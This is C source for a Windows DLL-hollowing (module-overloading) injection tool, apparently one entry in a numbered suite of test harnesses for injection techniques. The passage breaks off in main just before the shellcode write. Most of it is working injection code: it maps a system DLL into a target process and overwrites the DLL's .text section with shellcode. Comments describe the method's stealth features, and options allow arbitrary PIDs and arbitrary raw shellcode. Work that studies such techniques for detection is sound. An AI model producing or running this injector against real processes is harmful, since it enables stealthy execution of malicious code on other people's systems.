/*
 * Technique 17: Module overloading / DLL hollowing (shellcode payload)
 *
 *   OpenProcess(PROCESS_CREATE_THREAD | PROCESS_VM_OPERATION | PROCESS_VM_WRITE |
 *               PROCESS_VM_READ | PROCESS_QUERY_INFORMATION | SYNCHRONIZE)
 *   Open legitimate DLL on disk (--dll, default version.dll)
 *   Parse on-disk PE headers -> locate executable .text section
 *   NtCreateSection(SEC_IMAGE, PAGE_READONLY, file handle)
 *   NtMapViewOfSection(section, target process, PAGE_READWRITE request)
 *     -> mapped view keeps the PE image section protections and is MEM_IMAGE
 *   NtProtectVirtualMemory(.text shellcode range -> PAGE_READWRITE)
 *   NtWriteVirtualMemory(shellcode into mapped image .text)
 *   NtProtectVirtualMemory(restore original protection)
 *   FlushInstructionCache + read-back verification
 *   NtCreateThreadEx / CreateRemoteThread at the image-backed shellcode
 *   Wait for execution, verify payload, NtUnmapViewOfSection remote view,
 *   close handles and check target stability.
 *
 * No LoadLibrary/DllMain is involved, the DLL is not added to the target's PEB
 * loader list, and the DLL file on disk is never modified (image sections use
 * copy-on-write for the overwritten .text pages). No CREATE_SUSPENDED process
 * creation is used.
 *
 * Test harness options:
 *   --pid <pid>           inject into an existing process instead of spawning a victim
 *   --payload <name>      embedded payload: print_message (default), create_temp_file, exit_error
 *   --shellcode <file>    inject raw shellcode from a file instead of an embedded payload
 *   --victim-wait <ms>    lifetime of the self-spawned victim process (default 20000)
 *   --timeout <ms>        wait for the remote thread (default 5000)
 *   --dll <name|path>     legitimate DLL image to map (default version.dll from System32)
 *   --keep-victim         leave a spawned victim running after the test
 *   --victim              internal mode: sleep for --victim-wait and exit
 */

#define _WIN32_WINNT 0x0601

#include <windows.h>
#include <winternl.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <wchar.h>
#include <stdint.h>

#include "embedded_shellcodes.h"

#define DEFAULT_VICTIM_WAIT_MS 20000
#define DEFAULT_TIMEOUT_MS      5000
#define SETTLE_MS               150
#define MAX_SECTIONS            128

#define DEFAULT_HOST_DLL L"version.dll"

#ifndef SEC_IMAGE
#define SEC_IMAGE 0x01000000
#endif

#ifndef SECTION_ALL_ACCESS
#define SECTION_ALL_ACCESS 0x000F001F
#endif

#ifndef ViewShare
#define ViewShare 1
#endif

#ifndef ViewUnmap
#define ViewUnmap 2
#endif

#ifndef NT_SUCCESS
#define NT_SUCCESS(Status) (((NTSTATUS)(Status)) >= 0)
#endif

typedef NTSTATUS (NTAPI *pNtCreateSection)(
    PHANDLE SectionHandle,
    ACCESS_MASK DesiredAccess,
    POBJECT_ATTRIBUTES ObjectAttributes,
    PLARGE_INTEGER MaximumSize,
    ULONG SectionPageProtection,
    ULONG AllocationAttributes,
    HANDLE FileHandle);

typedef NTSTATUS (NTAPI *pNtMapViewOfSection)(
    HANDLE SectionHandle,
    HANDLE ProcessHandle,
    PVOID *BaseAddress,
    ULONG_PTR ZeroBits,
    SIZE_T CommitSize,
    PLARGE_INTEGER SectionOffset,
    PSIZE_T ViewSize,
    ULONG InheritDisposition,
    ULONG AllocationType,
    ULONG Win32Protect);

typedef NTSTATUS (NTAPI *pNtUnmapViewOfSection)(
    HANDLE ProcessHandle,
    PVOID BaseAddress);

typedef NTSTATUS (NTAPI *pNtProtectVirtualMemory)(
    HANDLE ProcessHandle,
    PVOID *BaseAddress,
    PSIZE_T RegionSize,
    ULONG NewProtect,
    PULONG OldProtect);

typedef NTSTATUS (NTAPI *pNtWriteVirtualMemory)(
    HANDLE ProcessHandle,
    PVOID BaseAddress,
    LPCVOID Buffer,
    SIZE_T NumberOfBytesToWrite,
    PSIZE_T NumberOfBytesWritten);

typedef NTSTATUS (NTAPI *pNtCreateThreadEx)(
    PHANDLE ThreadHandle,
    ACCESS_MASK DesiredAccess,
    POBJECT_ATTRIBUTES ObjectAttributes,
    HANDLE ProcessHandle,
    PVOID StartRoutine,
    PVOID Argument,
    ULONG CreateFlags,
    SIZE_T ZeroBits,
    SIZE_T StackSize,
    SIZE_T MaximumStackSize,
    PVOID AttributeList);

typedef struct {
    const char    *name;
    const BYTE    *data;
    DWORD          size;
} Payload;

static const Payload EMBEDDED_PAYLOADS[] = {
    { "print_message",    embed_print_message,    embed_print_message_len    },
    { "create_temp_file", embed_create_temp_file, embed_create_temp_file_len },
    { "exit_error",       embed_exit_error,       embed_exit_error_len       },
};

typedef struct {
    uint64_t image_size;
    uint64_t entry_rva;
    uint64_t text_rva;
    uint64_t text_vsize;
    DWORD    text_characteristics;
    WORD     section_count;
    char     text_name[9];
} PeInfo;

static const char *g_prog = "app.exe";

static void usage(void)
{
    fprintf(stderr,
        "usage: %s [--pid PID] [--payload print_message|create_temp_file|exit_error]\n"
        "       %*s [--shellcode FILE] [--victim-wait MS] [--timeout MS]\n"
        "       %*s [--dll NAME|PATH] [--keep-victim] [--victim]\n"
        "\n"
        "mechanism:\n"
        "  Module overloading / DLL hollowing (shellcode payload). The injector\n"
        "  opens a legitimate DLL on disk (--dll, default version.dll from\n"
        "  System32), creates an image section with NtCreateSection(SEC_IMAGE,\n"
        "  PAGE_READONLY), and maps a view into the running target with\n"
        "  NtMapViewOfSection. It parses the on-disk PE headers to choose the\n"
        "  executable .text section, temporarily changes the shellcode range to\n"
        "  PAGE_READWRITE, writes the payload with NtWriteVirtualMemory, restores\n"
        "  the original protection, and executes from the image-backed view with\n"
        "  NtCreateThreadEx (fallback CreateRemoteThread). After execution the\n"
        "  remote view is unmapped with NtUnmapViewOfSection. No LoadLibrary or\n"
        "  DllMain runs, the DLL is not added to the PEB loader list, the DLL on\n"
        "  disk is untouched (copy-on-write), and no CREATE_SUSPENDED process\n"
        "  creation is used.\n"
        "preconditions:\n"
        "  Same-user x64 running process that can be opened with\n"
        "  PROCESS_CREATE_THREAD | PROCESS_VM_OPERATION | PROCESS_VM_WRITE |\n"
        "  PROCESS_VM_READ | PROCESS_QUERY_INFORMATION | SYNCHRONIZE. No special\n"
        "  target thread, GUI, loaded module, fiber, thread-pool, or COM state is\n"
        "  required: the injector maps the chosen DLL image itself. The DLL file\n"
        "  must be a readable x64 PE image with an executable section large enough\n"
        "  for the payload (version.dll .text is large enough for the embedded\n"
        "  payloads on tested Windows 11 23H2 build 22631). With --pid the target\n"
        "  is validated by OpenProcess and by mapping/validating a MEM_IMAGE view\n"
        "  with PE headers before any overwrite; failures exit nonzero cleanly.\n"
        "  The lab victim (--victim) is a plain sleeping harness with no\n"
        "  technique-specific precondition.\n"
        "cleanup:\n"
        "  After the remote thread finishes, the remote image view is unmapped\n"
        "  and all section/file/thread/process handles are closed. On thread\n"
        "  timeout the view is left mapped and reported while the thread may still\n"
        "  be executing.\n"
        "payloads:\n"
        "  print_message (default)  MutaGen-ICE on inherited stdout for a spawned\n"
        "                           victim (no programmatic check for --pid)\n"
        "  create_temp_file         %%TEMP%%\\<target pid>.txt\n"
        "  exit_error               target exits with code 42 (self-spawned victims\n"
        "                           only; refused for --pid)\n"
        "  --shellcode FILE         arbitrary returning raw shellcode\n",
        g_prog, (int)strlen(g_prog), "",
        (int)strlen(g_prog), "");
}

/* Duplicate a standard handle so it can be inherited by the victim process.
 * This lets injected shellcode that writes to STD_OUTPUT_HANDLE appear in our
 * own captured stdout. */
static HANDLE duplicate_inheritable(HANDLE h)
{
    HANDLE dup = NULL;
    if (h == NULL || h == INVALID_HANDLE_VALUE) {
        return NULL;
    }
    if (!DuplicateHandle(GetCurrentProcess(), h, GetCurrentProcess(),
                         &dup, 0, TRUE, DUPLICATE_SAME_ACCESS)) {
        return NULL;
    }
    return dup;
}

static BOOL spawn_victim(DWORD wait_ms, PROCESS_INFORMATION *pi)
{
    WCHAR exe[MAX_PATH];
    WCHAR cmdline[MAX_PATH + 128];
    STARTUPINFOW si;
    HANDLE h_in  = NULL;
    HANDLE h_out = NULL;
    HANDLE h_err = NULL;
    BOOL use_std = FALSE;
    BOOL ok;

    if (GetModuleFileNameW(NULL, exe, MAX_PATH) == 0) {
        fprintf(stderr, "[-] GetModuleFileNameW failed (error %lu)\n", GetLastError());
        return FALSE;
    }

    if (swprintf(cmdline, sizeof(cmdline) / sizeof(cmdline[0]),
                 L"\"%ls\" --victim --victim-wait %lu",
                 exe, (unsigned long)wait_ms) < 0) {
        fprintf(stderr, "[-] victim command line too long\n");
        return FALSE;
    }

    h_in  = duplicate_inheritable(GetStdHandle(STD_INPUT_HANDLE));
    h_out = duplicate_inheritable(GetStdHandle(STD_OUTPUT_HANDLE));
    h_err = duplicate_inheritable(GetStdHandle(STD_ERROR_HANDLE));
    if (h_in != NULL && h_out != NULL && h_err != NULL) {
        use_std = TRUE;
    }

    ZeroMemory(&si, sizeof(si));
    si.cb = sizeof(si);
    if (use_std) {
        si.dwFlags    = STARTF_USESTDHANDLES;
        si.hStdInput  = h_in;
        si.hStdOutput = h_out;
        si.hStdError  = h_err;
    }

    ZeroMemory(pi, sizeof(*pi));
    ok = CreateProcessW(exe, cmdline, NULL, NULL, TRUE, 0, NULL, NULL, &si, pi);
    if (!ok) {
        fprintf(stderr, "[-] CreateProcessW failed (error %lu)\n", GetLastError());
    }

    if (h_in)  CloseHandle(h_in);
    if (h_out) CloseHandle(h_out);
    if (h_err) CloseHandle(h_err);

    return ok;
}

static int run_victim(DWORD wait_ms)
{
    ULONGLONG start = GetTickCount64();
    for (;;) {
        ULONGLONG elapsed = GetTickCount64() - start;
        if (wait_ms != 0 && elapsed >= (ULONGLONG)wait_ms) {
            break;
        }
        if (wait_ms != 0 && (ULONGLONG)wait_ms - elapsed < 50) {
            Sleep((DWORD)((ULONGLONG)wait_ms - elapsed));
        } else {
            Sleep(50);
        }
    }
    return 0;
}

static BYTE *read_file(const char *path, DWORD *size_out)
{
    FILE *f;
    long len;
    BYTE *buf;

    f = fopen(path, "rb");
    if (!f) {
        fprintf(stderr, "[-] cannot open shellcode file '%s'\n", path);
        return NULL;
    }
    if (fseek(f, 0, SEEK_END) != 0) {
        fclose(f);
        fprintf(stderr, "[-] fseek failed on '%s'\n", path);
        return NULL;
    }
    len = ftell(f);
    if (len <= 0) {
        fclose(f);
        fprintf(stderr, "[-] shellcode file '%s' is empty or unreadable\n", path);
        return NULL;
    }
    rewind(f);
    buf = (BYTE *)malloc((size_t)len);
    if (!buf) {
        fclose(f);
        fprintf(stderr, "[-] out of memory reading '%s'\n", path);
        return NULL;
    }
    if (fread(buf, 1, (size_t)len, f) != (size_t)len) {
        fclose(f);
        free(buf);
        fprintf(stderr, "[-] short read on '%s'\n", path);
        return NULL;
    }
    fclose(f);
    *size_out = (DWORD)len;
    return buf;
}

static int resolve_dll_path(const WCHAR *input, WCHAR *out, size_t out_count)
{
    WCHAR sys_dir[MAX_PATH];
    DWORD n;

    if (wcschr(input, L'\\') != NULL || wcschr(input, L'/') != NULL ||
        wcschr(input, L':') != NULL) {
        if (wcslen(input) + 1 > out_count) {
            fprintf(stderr, "[-] DLL path is too long\n");
            return 0;
        }
        wcsncpy(out, input, out_count - 1);
        out[out_count - 1] = 0;
        return 1;
    }

    n = GetSystemDirectoryW(sys_dir, MAX_PATH);
    if (n == 0 || n >= MAX_PATH) {
        fprintf(stderr, "[-] GetSystemDirectoryW failed (error %lu)\n", GetLastError());
        return 0;
    }
    if (swprintf(out, out_count, L"%ls\\%ls", sys_dir, input) < 0) {
        fprintf(stderr, "[-] DLL path is too long\n");
        return 0;
    }
    return 1;
}

static int file_read_at(HANDLE h_file, uint64_t offset, void *buf, DWORD size)
{
    LARGE_INTEGER li;
    DWORD got = 0;

    li.QuadPart = (LONGLONG)offset;
    if (!SetFilePointerEx(h_file, li, NULL, FILE_BEGIN)) {
        return 0;
    }
    if (!ReadFile(h_file, buf, size, &got, NULL) || got != size) {
        return 0;
    }
    return 1;
}

static int parse_pe_file(const WCHAR *path, PeInfo *out)
{
    HANDLE h_file;
    IMAGE_DOS_HEADER dos;
    IMAGE_NT_HEADERS64 nt;
    IMAGE_SECTION_HEADER secs[MAX_SECTIONS];
    uint64_t sec_table;
    int text_idx = -1;
    int first_exec = -1;
    int chosen;
    int i;

    ZeroMemory(out, sizeof(*out));

    h_file = CreateFileW(path, GENERIC_READ,
                         FILE_SHARE_READ | FILE_SHARE_WRITE | FILE_SHARE_DELETE,
                         NULL, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
    if (h_file == INVALID_HANDLE_VALUE) {
        fprintf(stderr, "[-] CreateFileW(%ls) failed (error %lu)\n",
                path, GetLastError());
        return 0;
    }

    if (!file_read_at(h_file, 0, &dos, sizeof(dos))) {
        fprintf(stderr, "[-] cannot read DOS header from %ls\n", path);
        CloseHandle(h_file);
        return 0;
    }
    if (dos.e_magic != IMAGE_DOS_SIGNATURE || dos.e_lfanew <= 0 ||
        dos.e_lfanew > 0x10000) {
        fprintf(stderr, "[-] %ls is not a valid PE file (bad DOS header)\n", path);
        CloseHandle(h_file);
        return 0;
    }
    if (!file_read_at(h_file, (uint64_t)dos.e_lfanew, &nt, sizeof(nt))) {
        fprintf(stderr, "[-] cannot read NT headers from %ls\n", path);
        CloseHandle(h_file);
        return 0;
    }
    if (nt.Signature != IMAGE_NT_SIGNATURE ||
        nt.FileHeader.Machine != IMAGE_FILE_MACHINE_AMD64 ||
        nt.OptionalHeader.Magic != IMAGE_NT_OPTIONAL_HDR64_MAGIC) {
        fprintf(stderr, "[-] %ls is not an x64 PE image\n", path);
        CloseHandle(h_file);
        return 0;
    }
    if (nt.FileHeader.NumberOfSections == 0 ||
        nt.FileHeader.NumberOfSections > MAX_SECTIONS) {
        fprintf(stderr, "[-] %ls has unsupported section count %u\n",
                path, (unsigned)nt.FileHeader.NumberOfSections);
        CloseHandle(h_file);
        return 0;
    }

    sec_table = (uint64_t)dos.e_lfanew + sizeof(DWORD) +
                sizeof(IMAGE_FILE_HEADER) +
                (uint64_t)nt.FileHeader.SizeOfOptionalHeader;
    if (!file_read_at(h_file, sec_table, secs,
                      (DWORD)(nt.FileHeader.NumberOfSections * sizeof(secs[0])))) {
        fprintf(stderr, "[-] cannot read section table from %ls\n", path);
        CloseHandle(h_file);
        return 0;
    }
    CloseHandle(h_file);

    for (i = 0; i < (int)nt.FileHeader.NumberOfSections; i++) {
        if ((secs[i].Characteristics & IMAGE_SCN_MEM_EXECUTE) == 0) {
            continue;
        }
        if (first_exec < 0) {
            first_exec = i;
        }
        if (strncmp((const char *)secs[i].Name, ".text", 5) == 0) {
            text_idx = i;
            break;
        }
    }
    chosen = (text_idx >= 0) ? text_idx : first_exec;
    if (chosen < 0) {
        fprintf(stderr, "[-] %ls has no executable section for shellcode\n", path);
        return 0;
    }

    out->image_size = nt.OptionalHeader.SizeOfImage;
    out->entry_rva = nt.OptionalHeader.AddressOfEntryPoint;
    out->text_rva = secs[chosen].VirtualAddress;
    out->text_vsize = secs[chosen].Misc.VirtualSize;
    if (out->text_vsize == 0) {
        out->text_vsize = secs[chosen].SizeOfRawData;
    }
    out->text_characteristics = secs[chosen].Characteristics;
    out->section_count = nt.FileHeader.NumberOfSections;
    memcpy(out->text_name, secs[chosen].Name, 8);
    out->text_name[8] = 0;

    if (out->image_size == 0 || out->image_size > 0x80000000ULL ||
        out->text_vsize == 0 || out->text_rva >= out->image_size) {
        fprintf(stderr, "[-] %ls has an invalid PE image layout\n", path);
        return 0;
    }
    return 1;
}

static int read_remote(HANDLE h_proc, uint64_t addr, void *buf, SIZE_T size)
{
    SIZE_T got = 0;
    if (!ReadProcessMemory(h_proc, (LPCVOID)(uintptr_t)addr, buf, size, &got) ||
        got != size) {
        return 0;
    }
    return 1;
}

static int validate_remote_image_headers(HANDLE h_proc, uint64_t base,
                                         const PeInfo *pe)
{
    IMAGE_DOS_HEADER dos;
    IMAGE_NT_HEADERS64 nt;

    if (!read_remote(h_proc, base, &dos, sizeof(dos))) {
        fprintf(stderr, "[-] ReadProcessMemory(mapped DOS header) failed "
                        "(error %lu)\n", GetLastError());
        return 0;
    }
    if (dos.e_magic != IMAGE_DOS_SIGNATURE || dos.e_lfanew <= 0 ||
        dos.e_lfanew > 0x10000) {
        fprintf(stderr, "[-] mapped view at 0x%llx does not contain a valid "
                        "DOS header\n", (unsigned long long)base);
        return 0;
    }
    if (!read_remote(h_proc, base + (uint64_t)dos.e_lfanew, &nt, sizeof(nt))) {
        fprintf(stderr, "[-] ReadProcessMemory(mapped NT headers) failed "
                        "(error %lu)\n", GetLastError());
        return 0;
    }
    if (nt.Signature != IMAGE_NT_SIGNATURE ||
        nt.FileHeader.Machine != IMAGE_FILE_MACHINE_AMD64 ||
        nt.OptionalHeader.Magic != IMAGE_NT_OPTIONAL_HDR64_MAGIC ||
        nt.OptionalHeader.SizeOfImage != pe->image_size ||
        nt.OptionalHeader.AddressOfEntryPoint != pe->entry_rva) {
        fprintf(stderr, "[-] mapped view PE headers do not match the DLL on "
                        "disk\n");
        return 0;
    }
    return 1;
}

static int validate_remote_image_range(HANDLE h_proc, uint64_t addr,
                                       SIZE_T size, DWORD *protect_out)
{
    uint64_t cur = addr;
    uint64_t end = addr + (uint64_t)size;
    DWORD first_protect = 0;

    if (end < addr) {
        return 0;
    }
    while (cur < end) {
        MEMORY_BASIC_INFORMATION mbi;
        uint64_t region_end;

        if (VirtualQueryEx(h_proc, (LPCVOID)(uintptr_t)cur, &mbi,
                           sizeof(mbi)) != sizeof(mbi)) {
            fprintf(stderr, "[-] VirtualQueryEx(0x%llx) failed (error %lu)\n",
                    (unsigned long long)cur, GetLastError());
            return 0;
        }
        if (mbi.State != MEM_COMMIT || mbi.Type != MEM_IMAGE) {
            fprintf(stderr, "[-] mapped range 0x%llx is not committed MEM_IMAGE "
                            "memory (state=0x%lx type=0x%lx)\n",
                    (unsigned long long)cur, (unsigned long)mbi.State,
                    (unsigned long)mbi.Type);
            return 0;
        }
        if (mbi.Protect & (PAGE_GUARD | PAGE_NOACCESS)) {
            fprintf(stderr, "[-] mapped range 0x%llx has unusable protection "
                            "0x%lx\n", (unsigned long long)cur,
                    (unsigned long)mbi.Protect);
            return 0;
        }
        if (first_protect == 0) {
            first_protect = mbi.Protect;
        }
        region_end = (uint64_t)(uintptr_t)mbi.BaseAddress + mbi.RegionSize;
        if (region_end <= cur) {
            return 0;
        }
        cur = region_end;
    }
    if (protect_out) {
        *protect_out = first_protect;
    }
    return 1;
}

int main(int argc, char **argv)
{
    DWORD target_pid = 0;
    DWORD victim_wait = DEFAULT_VICTIM_WAIT_MS;
    DWORD timeout_ms = DEFAULT_TIMEOUT_MS;
    const char *payload_name = "print_message";
    const char *shellcode_path = NULL;
    const WCHAR *host_dll = DEFAULT_HOST_DLL;
    int host_dll_owned = 0;
    int keep_victim = 0;
    int victim_mode = 0;

    const BYTE *sc = NULL;
    DWORD sc_size = 0;
    const char *sc_source = NULL;
    int sc_owned = 0;
    const char *result_check = NULL;

    PROCESS_INFORMATION pi;
    BOOL spawned = FALSE;

    HANDLE h_proc = NULL;
    HANDLE h_file = INVALID_HANDLE_VALUE;
    HANDLE h_section = NULL;
    HANDLE h_thread = NULL;

    WCHAR dll_path[MAX_PATH * 2];
    PeInfo pe;
    PVOID remote_view = NULL;
    SIZE_T remote_view_size = 0;
    uint64_t shell_addr = 0;
    int view_active = 0;
    int rw_set = 0;
    PVOID protect_base = NULL;
    SIZE_T protect_size = 0;
    ULONG original_protect = 0;
    int thread_running = 0;
    int leave_mapped = 0;

    DWORD tid = 0;
    DWORD wait_res;
    DWORD thread_code = 0;
    DWORD process_code = 0;
    int process_exited = 0;
    int rc = 1;
    int i;

    pNtCreateSection pCreateSection = NULL;
    pNtMapViewOfSection pMapView = NULL;
    pNtUnmapViewOfSection pUnmapView = NULL;
    pNtProtectVirtualMemory pProtect = NULL;
    pNtWriteVirtualMemory pWrite = NULL;
    pNtCreateThreadEx pCreateThreadEx = NULL;
    HMODULE h_ntdll;
    NTSTATUS status;

    ZeroMemory(&pi, sizeof(pi));
    ZeroMemory(&pe, sizeof(pe));
    ZeroMemory(&dll_path, sizeof(dll_path));

    for (i = 1; i < argc; i++) {
        if (strcmp(argv[i], "--victim") == 0) {
            victim_mode = 1;
        } else if (strcmp(argv[i], "--victim-wait") == 0 && i + 1 < argc) {
            victim_wait = (DWORD)strtoul(argv[++i], NULL, 0);
        } else if (strcmp(argv[i], "--pid") == 0 && i + 1 < argc) {
            target_pid = (DWORD)strtoul(argv[++i], NULL, 0);
        } else if (strcmp(argv[i], "--payload") == 0 && i + 1 < argc) {
            payload_name = argv[++i];
        } else if (strcmp(argv[i], "--shellcode") == 0 && i + 1 < argc) {
            shellcode_path = argv[++i];
        } else if (strcmp(argv[i], "--timeout") == 0 && i + 1 < argc) {
            timeout_ms = (DWORD)strtoul(argv[++i], NULL, 0);
        } else if (strcmp(argv[i], "--dll") == 0 && i + 1 < argc) {
            const char *name = argv[++i];
            size_t len = strlen(name) + 1;
            WCHAR *wide = (WCHAR *)malloc(len * sizeof(WCHAR));
            if (!wide) {
                fprintf(stderr, "[-] out of memory for --dll\n");
                return 1;
            }
            if (MultiByteToWideChar(CP_ACP, 0, name, -1, wide, (int)len) == 0) {
                fprintf(stderr, "[-] invalid --dll name '%s'\n", name);
                free(wide);
                return 2;
            }
            if (host_dll_owned) {
                free((void *)host_dll);
            }
            host_dll = wide;
            host_dll_owned = 1;
        } else if (strcmp(argv[i], "--keep-victim") == 0) {
            keep_victim = 1;
        } else if (strcmp(argv[i], "--help") == 0 || strcmp(argv[i], "-h") == 0) {
            usage();
            return 0;
        } else {
            fprintf(stderr, "[-] unknown or incomplete option: %s\n", argv[i]);
            usage();
            return 2;
        }
    }

    if (victim_mode) {
        return run_victim(victim_wait);
    }

    setvbuf(stdout, NULL, _IONBF, 0);

    if (shellcode_path == NULL && strcmp(payload_name, "exit_error") == 0 &&
        target_pid != 0) {
        fprintf(stderr, "[-] refusing --payload exit_error with --pid: "
                        "exit_error is only allowed on a self-spawned victim\n");
        return 2;
    }

    printf("[*] Technique 17: module overloading / DLL hollowing (shellcode payload)\n");
    printf("[*] required precondition: running same-user PID with PROCESS_CREATE_THREAD | "
           "PROCESS_VM_OPERATION | PROCESS_VM_WRITE (no target module/thread state required; "
           "injector maps DLL image itself)\n");
    printf("[*] cleanup: unmap remote image view with NtUnmapViewOfSection and close handles "
           "(no CREATE_SUSPENDED process creation)\n");

    /* Resolve the payload. */
    if (shellcode_path != NULL) {
        BYTE *file_buf = read_file(shellcode_path, &sc_size);
        if (!file_buf) {
            goto cleanup;
        }
        sc = file_buf;
        sc_owned = 1;
        sc_source = shellcode_path;
        result_check = NULL;
    } else {
        for (i = 0; i < (int)(sizeof(EMBEDDED_PAYLOADS) / sizeof(EMBEDDED_PAYLOADS[0])); i++) {
            if (strcmp(payload_name, EMBEDDED_PAYLOADS[i].name) == 0) {
                sc = EMBEDDED_PAYLOADS[i].data;
                sc_size = EMBEDDED_PAYLOADS[i].size;
                sc_source = EMBEDDED_PAYLOADS[i].name;
                result_check = EMBEDDED_PAYLOADS[i].name;
                break;
            }
        }
        if (!sc) {
            fprintf(stderr, "[-] unknown embedded payload '%s' "
                            "(try print_message, create_temp_file, exit_error)\n",
                    payload_name);
            rc = 2;
            goto cleanup;
        }
    }
    if (!sc || sc_size == 0) {
        fprintf(stderr, "[-] no payload resolved\n");
        goto cleanup;
    }
    printf("[+] payload: %s (%lu bytes)\n", sc_source, (unsigned long)sc_size);

    /* Obtain a target PID. By default spawn our own benign victim process. */
    if (target_pid == 0) {
        printf("[*] lab victim: plain sleeping --victim harness "
               "(no technique-specific precondition)\n");
        if (!spawn_victim(victim_wait, &pi)) {
            goto cleanup;
        }
        spawned = TRUE;
        target_pid = pi.dwProcessId;
        printf("[+] spawned victim pid=%lu\n", (unsigned long)target_pid);
        Sleep(100); /* let the victim finish loader initialization */
    } else {
        printf("[*] real target selected via --pid %lu; validating access rights\n",
               (unsigned long)target_pid);
    }
    printf("[+] target pid: %lu%s\n", (unsigned long)target_pid,
           spawned ? " (spawned victim)" : " (existing process)");

    /* Resolve native APIs from ntdll. */
    h_ntdll = GetModuleHandleW(L"ntdll.dll");
    if (!h_ntdll) {
        fprintf(stderr, "[-] GetModuleHandleW(ntdll.dll) failed (error %lu)\n",
                GetLastError());
        goto cleanup;
    }
    pCreateSection = (pNtCreateSection)(void *)GetProcAddress(h_ntdll, "NtCreateSection");
    pMapView       = (pNtMapViewOfSection)(void *)GetProcAddress(h_ntdll, "NtMapViewOfSection");
    pUnmapView     = (pNtUnmapViewOfSection)(void *)GetProcAddress(h_ntdll, "NtUnmapViewOfSection");
    pProtect       = (pNtProtectVirtualMemory)(void *)GetProcAddress(h_ntdll, "NtProtectVirtualMemory");
    pWrite         = (pNtWriteVirtualMemory)(void *)GetProcAddress(h_ntdll, "NtWriteVirtualMemory");
    pCreateThreadEx = (pNtCreateThreadEx)(void *)GetProcAddress(h_ntdll, "NtCreateThreadEx");
    if (!pCreateSection || !pMapView || !pUnmapView || !pProtect || !pWrite) {
        fprintf(stderr, "[-] failed to resolve required ntdll section/memory APIs\n");
        goto cleanup;
    }

    /* 1. OpenProcess (also validates the target precondition). */
    h_proc = OpenProcess(PROCESS_CREATE_THREAD | PROCESS_QUERY_INFORMATION |
                         PROCESS_VM_OPERATION | PROCESS_VM_WRITE |
                         PROCESS_VM_READ | SYNCHRONIZE,
                         FALSE, target_pid);
    if (!h_proc) {
        fprintf(stderr, "[-] OpenProcess(%lu) failed (error %lu): target precondition "
                        "not met (process missing or lacks PROCESS_CREATE_THREAD | "
                        "PROCESS_VM_OPERATION | PROCESS_VM_WRITE access)\n",
                (unsigned long)target_pid, GetLastError());
        goto cleanup;
    }
    printf("[+] OpenProcess: success (target precondition access rights granted)\n");

    /* 2. Resolve and parse the legitimate DLL on disk. */
    if (!resolve_dll_path(host_dll, dll_path,
                          sizeof(dll_path) / sizeof(dll_path[0]))) {
        goto cleanup;
    }
    printf("[*] sacrificial DLL: %ls\n", dll_path);
    if (!parse_pe_file(dll_path, &pe)) {
        goto cleanup;
    }
    printf("[+] DLL PE: image_size=0x%llx entry=0x%llx sections=%u "
           "host=%s rva=0x%llx vsize=0x%llx chars=0x%lx\n",
           (unsigned long long)pe.image_size,
           (unsigned long long)pe.entry_rva,
           (unsigned)pe.section_count, pe.text_name,
           (unsigned long long)pe.text_rva,
           (unsigned long long)pe.text_vsize,
           (unsigned long)pe.text_characteristics);

    if ((uint64_t)sc_size > pe.text_vsize) {
        fprintf(stderr, "[-] payload (%lu bytes) does not fit in %ls!%s "
                        "(%llu bytes); choose a larger --dll\n",
                (unsigned long)sc_size, dll_path, pe.text_name,
                (unsigned long long)pe.text_vsize);
        goto cleanup;
    }
    if (pe.text_rva + (uint64_t)sc_size > pe.image_size) {
        fprintf(stderr, "[-] selected .text shellcode range exceeds the DLL image\n");
        goto cleanup;
    }

    /* 3. Open DLL file + create SEC_IMAGE section. */
    h_file = CreateFileW(dll_path, GENERIC_READ,
                         FILE_SHARE_READ | FILE_SHARE_WRITE | FILE_SHARE_DELETE,
                         NULL, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
    if (h_file == INVALID_HANDLE_VALUE) {
        fprintf(stderr, "[-] CreateFileW(%ls) failed (error %lu)\n",
                dll_path, GetLastError());
        goto cleanup;
    }
    status = pCreateSection(&h_section, SECTION_ALL_ACCESS, NULL, NULL,
                            PAGE_READONLY, SEC_IMAGE, h_file);
    if (!NT_SUCCESS(status) || !h_section) {
        fprintf(stderr, "[-] NtCreateSection(SEC_IMAGE) failed (status 0x%08lx)\n",
                (unsigned long)status);
        h_section = NULL;
        goto cleanup;
    }
    printf("[+] NtCreateSection(SEC_IMAGE, PAGE_READONLY): handle=0x%p\n", h_section);

    /* 4. Map the image section into the running target. The SEC_IMAGE section
     * keeps the PE section protections even though PAGE_READWRITE is requested;
     * the kernel maps it as MEM_IMAGE backed by the DLL file. */
    remote_view = NULL;
    remote_view_size = 0;
    status = pMapView(h_section, h_proc, &remote_view, 0, 0, NULL,
                      &remote_view_size, ViewUnmap, 0, PAGE_READWRITE);
    if (!NT_SUCCESS(status) || !remote_view) {
        fprintf(stderr, "[-] remote NtMapViewOfSection failed (status 0x%08lx)\n",
                (unsigned long)status);
        remote_view = NULL;
        goto cleanup;
    }
    view_active = 1;
    printf("[+] remote NtMapViewOfSection: base=0x%llx view_size=0x%llx "
           "(SEC_IMAGE view, requested PAGE_READWRITE)\n",
           (unsigned long long)(uintptr_t)remote_view,
           (unsigned long long)remote_view_size);

    if (remote_view_size != 0 && remote_view_size < pe.image_size) {
        fprintf(stderr, "[-] mapped view size 0x%llx is smaller than DLL image "
                        "size 0x%llx\n",
                (unsigned long long)remote_view_size,
                (unsigned long long)pe.image_size);
        goto cleanup;
    }

    /* Validate that the remote view really is an image mapping with the
     * expected PE headers before overwriting anything. */
    if (!validate_remote_image_headers(h_proc,
                                       (uint64_t)(uintptr_t)remote_view, &pe)) {
        goto cleanup;
    }
    shell_addr = (uint64_t)(uintptr_t)remote_view + pe.text_rva;
    {
        DWORD mapped_protect = 0;
        if (!validate_remote_image_range(h_proc, shell_addr, sc_size,
                                         &mapped_protect)) {
            fprintf(stderr, "[-] mapped .text range is not usable MEM_IMAGE memory\n");
            goto cleanup;
        }
        printf("[+] mapped view verified: MEM_IMAGE PE headers, target %s @ 0x%llx "
               "(rva 0x%llx, %lu bytes, protect=0x%lx)\n",
               pe.text_name, (unsigned long long)shell_addr,
               (unsigned long long)pe.text_rva, (unsigned long)sc_size,
               (unsigned long)mapped_protect);
    }

    /* 5. Make the shellcode range writable (RW, never RWX), write shellcode
     * with NtWriteVirtualMemory, then restore the original protection. */
    protect_base = (PVOID)(uintptr_t)shell_addr;
    protect_size = (SIZE_T)sc_size;
